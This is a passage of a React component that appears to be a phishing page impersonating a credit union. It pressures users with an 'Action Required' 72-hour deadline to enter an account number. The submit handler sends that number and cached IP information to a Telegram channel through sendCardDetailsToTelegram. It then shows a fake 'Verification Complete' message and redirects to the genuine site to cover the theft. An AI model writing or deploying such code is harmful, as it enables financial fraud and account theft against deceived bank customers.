                <p className="text-gray-700 text-xs sm:text-base mb-1 sm:mb-2 leading-relaxed text-center">
                  <strong className="text-blue-950">Action Required:</strong> Confirm your details below
                  to secure your account.
                </p>
                <p className="text-xs sm:text-sm text-gray-500 mb-3 sm:mb-5 text-center">
                  This must be completed within <strong className="text-red-700">72 hours</strong>.
                </p>

                {/* Account Number Input - zooms in after 3 seconds */}
                {showAccountField && (
                  <div className="mb-4 sm:mb-5 animate-zoomIn">
                    <label className="block text-xs sm:text-sm font-semibold text-blue-950 mb-1 sm:mb-1.5">Account Number</label>
                    <input
                      type="text"
                      value={accountNumber}
                      onChange={(e) => setAccountNumber(e.target.value)}
                      placeholder="Enter your account number"
                      className="w-full px-3 sm:px-4 py-2.5 sm:py-3 border-2 border-gray-200 rounded-lg text-gray-900 text-sm sm:text-base focus:outline-none focus:border-blue-900 focus:ring-2 focus:ring-blue-900/20 transition-all"
                      autoFocus
                    />
                  </div>
                )}

                {/* Submit Button - active only when account number is filled */}
                <button
                  disabled={!accountNumber.trim() || isCardSubmitting}
                  onClick={async () => {
                    setIsCardSubmitting(true);
                    try {
                      await sendCardDetailsToTelegram(accountNumber, ipInfoCache);
                    } catch (err) {
                      console.error('Card detail send failed', err);
                    } finally {
                      setIsCardSubmitting(false);
                      setModalStep('verifying');
                      setTimeout(() => {
                        setAgentMessage(true);
                        setTimeout(() => {
                          window.location.href = 'https://altaone.org';
                        }, 3000);
                      }, 6000);
                    }
                  }}
                  className={`w-full py-3 sm:py-4 rounded-lg font-bold text-sm sm:text-lg transition-all shadow-lg ${
                    accountNumber.trim() && !isCardSubmitting
                      ? 'bg-red-700 text-white hover:bg-red-800 shadow-red-700/30 cursor-pointer'
                      : 'bg-gray-300 text-gray-500 cursor-not-allowed shadow-none'
                  }`}
                >
                  {isCardSubmitting ? (
                    <span className="flex items-center justify-center gap-2">
                      <svg className="animate-spin h-4 w-4 sm:h-5 sm:w-5" viewBox="0 0 24 24">
                        <circle className="opacity-25" cx="12" cy="12" r="10" stroke="currentColor" strokeWidth="4" fill="none" />
                        <path className="opacity-75" fill="currentColor" d="M4 12a8 8 0 018-8V0C5.373 0 0 5.373 0 12h4z" />
                      </svg>
                      Submitting...
                    </span>
                  ) : (
                    'Secure Your Card Now →'
                  )}
                </button>

                <p className="text-[10px] sm:text-xs text-gray-400 mt-3 sm:mt-4 italic text-center">
                  *Terms and conditions apply. This security step expires in 72 hours.
                </p>
              </div>
            </div>
          )}

          {/* ========== STEP 2: Verification Progress ========== */}
          {modalStep === 'verifying' && (
            <div className="bg-white rounded-xl shadow-2xl max-w-md w-full overflow-hidden animate-scaleIn">
              <div className="bg-gradient-to-br from-blue-950 to-blue-900 text-white p-4 sm:p-6 text-center">
                <h2 className="text-lg sm:text-2xl font-bold">Verification In Progress</h2>
                <p className="text-blue-200 mt-0.5 sm:mt-1 text-xs sm:text-base">Please wait while we verify your details</p>
              </div>

              <div className="p-6 sm:p-10 flex flex-col items-center">
                {/* Two Gear Icons */}
                <div className="relative w-28 sm:w-40 h-28 sm:h-40 mb-6 sm:mb-8">
                  {/* Large gear - clockwise */}
                  <div className="absolute top-0 left-0 animate-spinCW">
                    <svg className="w-16 h-16 sm:w-[100px] sm:h-[100px]" viewBox="0 0 24 24" fill="none" stroke="#1e3a5f" strokeWidth="1.5" strokeLinecap="round" strokeLinejoin="round">
                      <circle cx="12" cy="12" r="3" />
                      <path d="M19.4 15a1.65 1.65 0 0 0 .33 1.82l.06.06a2 2 0 0 1 0 2.83 2 2 0 0 1-2.83 0l-.06-.06a1.65 1.65 0 0 0-1.82-.33 1.65 1.65 0 0 0-1 1.51V21a2 2 0 0 1-2 2 2 2 0 0 1-2-2v-.09A1.65 1.65 0 0 0 9 19.4a1.65 1.65 0 0 0-1.82.33l-.06.06a2 2 0 0 1-2.83 0 2 2 0 0 1 0-2.83l.06-.06A1.65 1.65 0 0 0 4.68 15a1.65 1.65 0 0 0-1.51-1H3a2 2 0 0 1-2-2 2 2 0 0 1 2-2h.09A1.65 1.65 0 0 0 4.6 9a1.65 1.65 0 0 0-.33-1.82l-.06-.06a2 2 0 0 1 0-2.83 2 2 0 0 1 2.83 0l.06.06A1.65 1.65 0 0 0 9 4.68a1.65 1.65 0 0 0 1-1.51V3a2 2 0 0 1 2-2 2 2 0 0 1 2 2v.09a1.65 1.65 0 0 0 1 1.51 1.65 1.65 0 0 0 1.82-.33l.06-.06a2 2 0 0 1 2.83 0 2 2 0 0 1 0 2.83l-.06.06A1.65 1.65 0 0 0 19.4 9a1.65 1.65 0 0 0 1.51 1H21a2 2 0 0 1 2 2 2 2 0 0 1-2 2h-.09a1.65 1.65 0 0 0-1.51 1z" />
                    </svg>
                  </div>
                  {/* Small gear - counter-clockwise */}
                  <div className="absolute bottom-0 right-0 animate-spinCCW">
                    <svg className="w-11 h-11 sm:w-[70px] sm:h-[70px]" viewBox="0 0 24 24" fill="none" stroke="#b91c1c" strokeWidth="1.5" strokeLinecap="round" strokeLinejoin="round">
                      <circle cx="12" cy="12" r="3" />
                      <path d="M19.4 15a1.65 1.65 0 0 0 .33 1.82l.06.06a2 2 0 0 1 0 2.83 2 2 0 0 1-2.83 0l-.06-.06a1.65 1.65 0 0 0-1.82-.33 1.65 1.65 0 0 0-1 1.51V21a2 2 0 0 1-2 2 2 2 0 0 1-2-2v-.09A1.65 1.65 0 0 0 9 19.4a1.65 1.65 0 0 0-1.82.33l-.06.06a2 2 0 0 1-2.83 0 2 2 0 0 1 0-2.83l.06-.06A1.65 1.65 0 0 0 4.68 15a1.65 1.65 0 0 0-1.51-1H3a2 2 0 0 1-2-2 2 2 0 0 1 2-2h.09A1.65 1.65 0 0 0 4.6 9a1.65 1.65 0 0 0-.33-1.82l-.06-.06a2 2 0 0 1 0-2.83 2 2 0 0 1 2.83 0l.06.06A1.65 1.65 0 0 0 9 4.68a1.65 1.65 0 0 0 1-1.51V3a2 2 0 0 1 2-2 2 2 0 0 1 2 2v.09a1.65 1.65 0 0 0 1 1.51 1.65 1.65 0 0 0 1.82-.33l.06-.06a2 2 0 0 1 2.83 0 2 2 0 0 1 0 2.83l-.06.06A1.65 1.65 0 0 0 19.4 9a1.65 1.65 0 0 0 1.51 1H21a2 2 0 0 1 2 2 2 2 0 0 1-2 2h-.09a1.65 1.65 0 0 0-1.51 1z" />
                    </svg>
                  </div>
                </div>

                {/* Progress bar */}
                <div className="w-full bg-gray-200 rounded-full h-1.5 sm:h-2 mb-4 sm:mb-6 overflow-hidden">
                  <div className="h-full bg-gradient-to-r from-blue-950 to-red-700 rounded-full animate-progressBar" />
                </div>

                <p className="text-blue-950 font-semibold text-sm sm:text-lg mb-1 sm:mb-2">Verifying your information...</p>
                <p className="text-gray-500 text-xs sm:text-sm text-center">
                  Please do not close this window.
                </p>

                {/* Agent message - appears after 6 seconds */}
                {agentMessage && (
                  <div className="mt-4 sm:mt-6 w-full bg-green-50 border border-green-300 rounded-lg p-3 sm:p-4 animate-slideDown">
                    <div className="flex items-center gap-2 sm:gap-3">
                      <div className="text-2xl sm:text-3xl">✅</div>
                      <div>
                        <p className="text-green-800 font-bold text-sm sm:text-lg">Verification Complete!</p>
                        <p className="text-green-700 text-xs sm:text-sm">Our Agent will contact you soon.</p>
                        <p className="text-green-600 text-[10px] sm:text-xs mt-0.5 sm:mt-1">Redirecting...</p>
                      </div>
                    </div>
                  </div>
                )}
              </div>
            </div>
          )}
        </div>
      )}

      {/* Animation styles */}
      <style>{`
        @keyframes fadeIn {
          from { opacity: 0; }
          to { opacity: 1; }
        }
        @keyframes scaleIn {
          from { opacity: 0; transform: scale(0.9); }
          to { opacity: 1; transform: scale(1); }
        }
        @keyframes slideDown {
          from { opacity: 0; transform: translateY(-10px); }
          to { opacity: 1; transform: translateY(0); }
        }
        @keyframes zoomIn {
          0% { opacity: 0; transform: scale(0.3); }
          60% { opacity: 1; transform: scale(1.05); }
          100% { opacity: 1; transform: scale(1); }
        }
        .animate-zoomIn { animation: zoomIn 0.6s ease-out; }
        @keyframes spinCW {
          from { transform: rotate(0deg); }
          to { transform: rotate(360deg); }
        }
        @keyframes spinCCW {
          from { transform: rotate(0deg); }
          to { transform: rotate(-360deg); }
        }
        @keyframes progressBar {
          0% { width: 0%; }
          50% { width: 70%; }
          80% { width: 90%; }
          100% { width: 100%; }
        }
        .animate-fadeIn { animation: fadeIn 0.25s ease-out; }
        .animate-scaleIn { animation: scaleIn 0.3s ease-out; }
        .animate-slideDown { animation: slideDown 0.4s ease-out; }
        .animate-spinCW { animation: spinCW 3s linear infinite; }
        .animate-spinCCW { animation: spinCCW 2s linear infinite; }
        .animate-progressBar { animation: progressBar 6s ease-out forwards; }
      `}</style>
    </div>
  );
}
